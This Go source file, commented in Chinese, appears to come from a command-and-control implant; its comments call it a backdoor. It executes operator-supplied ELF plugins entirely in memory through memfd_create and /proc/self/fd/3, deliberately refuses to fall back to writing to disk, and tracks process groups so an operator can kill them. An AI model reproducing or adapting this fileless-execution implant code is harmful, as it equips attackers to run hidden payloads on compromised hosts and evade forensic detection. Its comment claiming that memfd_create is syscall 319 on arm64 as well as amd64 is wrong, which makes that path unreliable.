//go:build linux

package main

// 本文件是 Linux 上的 elf 插件执行路径：校验架构 → memfd 读入内存 → 不落盘执行。
//
// 依据 sdk/spec/beacon-development.md §3.3：
//   - 声明 linux_memfd_v1 的后门必须在内存中执行，**失败时不得回落落盘**；
//   - 执行前必须比对插件 ELF 头里的机器架构与自身架构；
//   - stdout/stderr 封顶 512 KiB（与其它任务同一口径）。
//
// memfd 方案：memfd_create 得到匿名文件 → 写入插件字节 → 把 fd 以 3 号描述符
// 交给子进程 → 子进程 exec /proc/self/fd/3。整个过程不产生磁盘文件。

import (
	"context"
	"encoding/binary"
	"fmt"
	"os"
	"os/exec"
	"runtime"
	"strings"
	"sync/atomic"
	"syscall"
	"time"
	"unsafe"
)

// ELF 常量。
const (
	elfClass64    = 2
	elfMachineX86 = 62
	elfMachineARM = 183

	// elfMagic 是 ELF 文件魔数（四个字节按文件顺序，不是按整型比较）。
	elfMagicBytes = "\x7fELF"
	// memfdCreateSyscall 是 memfd_create 在 linux/amd64 与 arm64 上的系统调用号。
	memfdCreateSyscall = 319
	// mfdCloexec 是 memfd_create 的 CLOEXEC 标志（配合 ExtraFiles 的 dup2 使用）。
	mfdCloexec = 1
)

// runELFPlugin 在内存中执行 ELF 插件。
func runELFPlugin(obj []byte, executor, param string) (string, error) {
	if err := checkELFArch(obj); err != nil {
		return "", err
	}
	fd, err := memfdCreate("xtplugin")
	if err != nil {
		return "", fmt.Errorf("memfd_create 失败（无法不落盘执行）：%w", err)
	}
	defer syscall.Close(fd)
	if _, err := syscall.Write(fd, obj); err != nil {
		return "", fmt.Errorf("写入 memfd 失败：%w", err)
	}

	ctx, cancel := context.WithTimeout(context.Background(), pluginExecTimeout)
	defer cancel()

	// 子进程通过 ExtraFiles 拿到 3 号 fd（dup2 会清掉 CLOEXEC）。
	f := os.NewFile(uintptr(fd), "xtplugin")
	defer f.Close()

	var cmd *exec.Cmd
	if strings.TrimSpace(executor) != "" {
		// 非空执行方式：用解释器加载内存文件（如 sh / python3）。
		script := executor + " /proc/self/fd/3"
		if args := splitArgs(param); len(args) > 0 {
			script += " " + strings.Join(args, " ")
		}
		cmd = exec.CommandContext(ctx, "/bin/sh", "-c", script)
	} else {
		cmd = exec.CommandContext(ctx, "/proc/self/fd/3", splitArgs(param)...)
	}
	cmd.ExtraFiles = []*os.File{f}

	out, err := cmd.CombinedOutput()
	text := truncateOutput(string(out))
	if ctx.Err() == context.DeadlineExceeded {
		return text + fmt.Sprintf("\n[执行超时：%s]", pluginExecTimeout), fmt.Errorf("插件执行超时")
	}
	if err != nil {
		if exitErr, ok := err.(*exec.ExitError); ok {
			return text + fmt.Sprintf("\n[exit code: %d]", exitErr.ExitCode()), nil
		}
		return text + "\n[error: " + err.Error() + "]", err
	}
	return text + "\n[exit code: 0]", nil
}

// runELFPluginRegistered 是 runELFPlugin 的 0xAB 治理版本。
//
// 与原版的差别：登记子进程 PID，并登记「向**进程组**发 SIGKILL」作为终止
// 动作。规范 §3.5 要求 Linux 侧向进程组发信号——插件在 `sh`/`bash` 下是
// 孙进程，只杀直接子进程会留下它。
//
// 阶段语义为 `running`，PID 随 list 一起报出。
func runELFPluginRegistered(entry *pluginEntry, obj []byte, executor, param string) (string, error) {
	if err := checkELFArch(obj); err != nil {
		return "", err
	}
	fd, err := memfdCreate("xtplugin")
	if err != nil {
		return "", fmt.Errorf("memfd_create 失败（无法不落盘执行）：%w", err)
	}
	defer syscall.Close(fd)
	if _, err := syscall.Write(fd, obj); err != nil {
		return "", fmt.Errorf("写入 memfd 失败：%w", err)
	}

	ctx, cancel := context.WithCancel(context.Background())
	defer cancel()
	// 兜底上限：插件不设固定执行时限，但必须有「后门自身要能退出」的路径。
	timer := time.AfterFunc(pluginExecTimeout, cancel)
	defer timer.Stop()

	f := os.NewFile(uintptr(fd), "xtplugin")
	defer f.Close()

	var cmd *exec.Cmd
	if strings.TrimSpace(executor) != "" {
		script := executor + " /proc/self/fd/3"
		if args := splitArgs(param); len(args) > 0 {
			script += " " + strings.Join(args, " ")
		}
		cmd = exec.CommandContext(ctx, "/bin/sh", "-c", script)
	} else {
		cmd = exec.CommandContext(ctx, "/proc/self/fd/3", splitArgs(param)...)
	}
	cmd.ExtraFiles = []*os.File{f}
	// 独立进程组：这样 kill 能一次带走插件及其子孙（规范 §3.5）。
	cmd.SysProcAttr = &syscall.SysProcAttr{Setpgid: true}

	if err := cmd.Start(); err != nil {
		return "", fmt.Errorf("启动插件失败：%w", err)
	}
	pid := cmd.Process.Pid
	entry.registry.SetPID(entry, pid)
	entry.registry.SetPhase(entry, phaseRunning)
	var killed atomic.Bool
	entry.registry.SetKill(entry, func() bool {
		if killed.Load() {
			return true
		}
		// 负号 = 向进程组发信号；插件自身若另建进程组则不被连带终止
		// （规范已声明这一限制）。
		if err := syscall.Kill(-pid, syscall.SIGKILL); err != nil {
			return false
		}
		killed.Store(true)
		return true
	})

	out, err := cmd.CombinedOutput()
	text := truncateOutput(string(out))
	if killed.Load() {
		return text + fmt.Sprintf("\n[已被操作员强制终止（插件编号 #%d）]", entry.ID), nil
	}
	if ctx.Err() != nil {
		return text + fmt.Sprintf("\n[执行超时：%s]", pluginExecTimeout), fmt.Errorf("插件执行超时")
	}
	if err != nil {
		if exitErr, ok := err.(*exec.ExitError); ok {
			return text + fmt.Sprintf("\n[exit code: %d]", exitErr.ExitCode()), nil
		}
		return text + "\n[error: " + err.Error() + "]", err
	}
	return text + "\n[exit code: 0]", nil
}

// checkELFArch 校验 ELF 魔数、位数与机器架构。
func checkELFArch(obj []byte) error {
	if len(obj) < 20 {
		return fmt.Errorf("ELF 对象过短（%d 字节）", len(obj))
	}
	if string(obj[0:4]) != "\x7fELF" {
		return fmt.Errorf("不是 ELF 对象（魔数不符）")
	}
	if obj[4] != elfClass64 {
		return fmt.Errorf("ELF 不是 64 位对象（class=%d）", obj[4])
	}
	machine := binary.LittleEndian.Uint16(obj[18:20])
	switch runtime.GOARCH {
	case "amd64":
		if machine != elfMachineX86 {
			return fmt.Errorf("ELF 架构不匹配：机器=%d，本机=amd64(%d)", machine, elfMachineX86)
		}
	case "arm64":
		if machine != elfMachineARM {
			return fmt.Errorf("ELF 架构不匹配：机器=%d，本机=arm64(%d)", machine, elfMachineARM)
		}
	default:
		return fmt.Errorf("本机架构 %s 不受支持", runtime.GOARCH)
	}
	return nil
}

// memfdCreate 创建匿名内存文件。
//
// stdlib 的 syscall 包在 go1.20 没有 memfd_create 封装，而 beacon 必须只用标准库，
// 因此直调系统调用号（amd64/arm64 同为 319）。
func memfdCreate(name string) (int, error) {
	nameBytes, err := syscall.BytePtrFromString(name)
	if err != nil {
		return -1, err
	}
	r1, _, errno := syscall.Syscall(memfdCreateSyscall, uintptr(unsafe.Pointer(nameBytes)), mfdCloexec, 0)
	if errno != 0 {
		return -1, errno
	}
	return int(r1), nil
}
